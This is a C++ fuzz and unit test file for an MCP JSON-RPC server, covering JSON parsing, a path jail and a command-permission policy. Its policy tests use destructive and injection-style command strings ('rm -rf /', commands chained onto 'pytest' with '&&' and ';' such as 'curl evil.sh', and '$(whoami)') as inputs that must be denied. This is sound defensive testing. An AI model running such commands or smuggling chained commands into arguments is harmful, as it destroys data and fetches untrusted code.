#include <cassert>
#include <cstdint>
#include <iostream>
#include <random>
#include <string>

#include "cli/cli/core/mcp_internal/mcp_io_jail.hpp"
#include "cli/cli/core/mcp_internal/mcp_json.hpp"
#include "cli/cli/core/mcp_internal/mcp_policy_eval.hpp"
#include "cli/cli/core/mcp_internal/mcp_tisc_subgraph.hpp"
#include "cli/cli/core/mcp_server.hpp"

int main() {
  using t81::cli::fuzz_mcp_jsonrpc_input;
  using namespace t81::cli::mcp_detail;

  // 1. Valid JSON-RPC request object with typed fields, glob, and policy text.
  const std::string valid =
      R"({"jsonrpc":"2.0","id":1,"method":"tools/call","compact":true,"limit":42,"threshold":0.5,"max_steps":100,"pattern":"src/**/*.cpp","path":"src/tools/mcp.cpp","policy":"floor tools/call = -1","advisory":"CVE-2026-0001"})";
  assert(fuzz_mcp_jsonrpc_input(valid));

  // 2. Duplicate keys must be rejected.
  assert(!fuzz_mcp_jsonrpc_input(R"({"a":1,"a":2})"));

  // 3. Excessive nesting (> kMaxDepth = 64) must fail closed without stack overflow.
  std::string deep(80, '[');
  deep.append(80, ']');
  assert(!fuzz_mcp_jsonrpc_input(deep));

  // 4. Malformed escapes, truncated strings, trailing garbage, and embedded NULs.
  assert(!fuzz_mcp_jsonrpc_input(R"({"method":"\u12ZZ"})"));
  assert(!fuzz_mcp_jsonrpc_input(R"({"method":"unterminated)"));
  assert(!fuzz_mcp_jsonrpc_input(R"({"id":1} trailing)"));
  std::string with_nul("{\"path\":\"foo");
  with_nul.push_back('\0');
  with_nul.append("bar\"}");
  (void)fuzz_mcp_jsonrpc_input(with_nul);

  // 5. Integer overflow and adversarial glob/policy inputs must not throw or crash.
  assert(fuzz_mcp_jsonrpc_input(R"({"limit":999999999999999999999999999999,"max_steps":-1})"));
  assert(!fuzz_mcp_jsonrpc_input("**/**/**/**/**\na/b/c/d/e/f/g/h"));

  // 6. Deterministic pseudo-random fuzz corpus smoke (500 cases).
  std::mt19937_64 rng(0x5438315F534D4F4BULL);
  std::uniform_int_distribution<size_t> len_dist(1, 256);
  std::uniform_int_distribution<int> byte_dist(0, 255);
  for (int i = 0; i < 500; ++i) {
    std::string buf(len_dist(rng), '\0');
    for (char& c : buf) {
      c = static_cast<char>(byte_dist(rng));
    }
    (void)fuzz_mcp_jsonrpc_input(buf);
  }

  // 7. Direct unit tests for modularized mcp_internal components (RFC-00D8).
  {
    // mcp_json: array preservation + hex decode
    JsonNode node;
    ScopedJsonParser p(R"({"arr":["a","b",3]})");
    assert(p.parse(node));
    assert(node.kind == JsonNode::Kind::Object);
    assert(node.obj.at("arr").kind == JsonNode::Kind::Array);
    assert(node.obj.at("arr").arr.size() == 3);
    assert(node.obj.at("arr").arr[1].str == "b");

    std::vector<uint8_t> hex_out;
    assert(decode_hex_bytes("deadbeef", hex_out) && hex_out.size() == 4 && hex_out[0] == 0xde);
    assert(!decode_hex_bytes("abc", hex_out));

    // mcp_io_jail: escape refusal and NUL rejection
    PathJail jail;
    jail.roots.push_back(fs::temp_directory_path());
    fs::path resolved;
    assert(!jail.resolve(std::string("bad\0path", 8), resolved));
    assert(!jail.resolve("../outside_escape_probe", resolved));

    // mcp_policy_eval: comment-injection resistance, glob precedence, immutable boundary
    const std::string pol = "; action-policy:deploy=observe-only\n"
                            "(policy\n"
                            "  (require-axion-event (reason \"allow-cmd:pytest*\"))\n"
                            "  (require-axion-event (reason \"defer-cmd:pytest --slow*\"))\n"
                            "  (require-axion-event (reason \"deny-cmd:rm -rf *\"))\n"
                            ")\n";
    assert(resolve_floor(pol, "deploy") == "fail-closed");
    assert(glob_match_path("src/**/*.cpp", "src/a/b/c.cpp"));
    assert(!glob_match_path("src/*.cpp", "src/a/b/c.cpp"));
    assert(evaluate_command_capability(pol, "rm -rf /").verdict == PathCapVerdict::Deny);
    assert(evaluate_command_capability(pol, "pytest --slow -q").verdict == PathCapVerdict::Defer);
    assert(evaluate_command_capability(pol, "pytest -q").verdict == PathCapVerdict::Allow);
    // Shell command chaining & substitution must not bypass allow-cmd:* rules.
    assert(evaluate_command_capability(pol, "pytest && rm -rf /").verdict == PathCapVerdict::Deny);
    assert(evaluate_command_capability(pol, "pytest; curl evil.sh").verdict ==
           PathCapVerdict::None);
    assert(evaluate_command_capability(pol, "pytest $(whoami)").verdict == PathCapVerdict::Deny);
    assert(evaluate_command_capability(pol, "pytest -q && pytest -v").verdict ==
           PathCapVerdict::Allow);
    const std::string imm_dr =
        build_decision_reason_json("ERR_AXION_POLICY_IMMUTABLE", "", "axion_root.apl", -1);
    assert(imm_dr.find("\"flippable\":false") != std::string::npos);

    // RFC-00D4-PQC Phase C: crypto-epoch policy resolution & monotonic floor
    assert(crypto_epoch_rank("permissive-classical") == 0);
    assert(crypto_epoch_rank("quarantine-classical") == 1);
    assert(crypto_epoch_rank("require-hybrid-pqc") == 2);
    assert(crypto_epoch_rank("require-hash-based-pqc") == 3);
    assert(crypto_epoch_rank("bogus-mode") == -1);
    const std::string pqc_pol =
        "(policy\n"
        "  (require-axion-event (reason \"crypto-epoch:quarantine-classical\"))\n"
        "  (require-axion-event (reason \"crypto-epoch:require-hybrid-pqc\"))\n"
        ")\n";
    const auto pqc_res = resolve_crypto_epoch(pqc_pol);
    assert(pqc_res.ok && pqc_res.present && pqc_res.mode == "require-hybrid-pqc");
    assert(stricter_crypto_epoch("require-hybrid-pqc", "permissive-classical") ==
           "require-hybrid-pqc");
    assert(stricter_crypto_epoch("quarantine-classical", "require-hash-based-pqc") ==
           "require-hash-based-pqc");
    const std::string bad_pqc_pol =
        "(policy (require-axion-event (reason \"crypto-epoch:not-a-real-mode\")))\n";
    const auto bad_pqc_res = resolve_crypto_epoch(bad_pqc_pol);
    assert(!bad_pqc_res.ok && bad_pqc_res.present &&
           bad_pqc_res.invalid_value == "not-a-real-mode");

    // mcp_tisc_subgraph: static verifier & trap names
    t81::tisc::Program empty_prog;
    assert(!verify_tisc_subgraph(empty_prog).ok);
    assert(verify_tisc_subgraph(empty_prog).verdict == "REJECT_EMPTY_PROGRAM");
    t81::tisc::Program ok_prog;
    ok_prog.insns.push_back(t81::tisc::Insn{t81::tisc::Opcode::LoadImm, 0, 1, 0});
    ok_prog.insns.push_back(t81::tisc::Insn{t81::tisc::Opcode::Halt, 0, 0, 0});
    assert(verify_tisc_subgraph(ok_prog).ok);
    assert(verify_tisc_subgraph(ok_prog).verdict == "VERIFIED_OK");
    assert(std::string(trap_name_str(t81::vm::Trap::SecurityFault)) == "SecurityFault");
  }

  std::cout << "t81_mcp_jsonrpc_fuzz_smoke_test: PASSED\n";
  return 0;
}
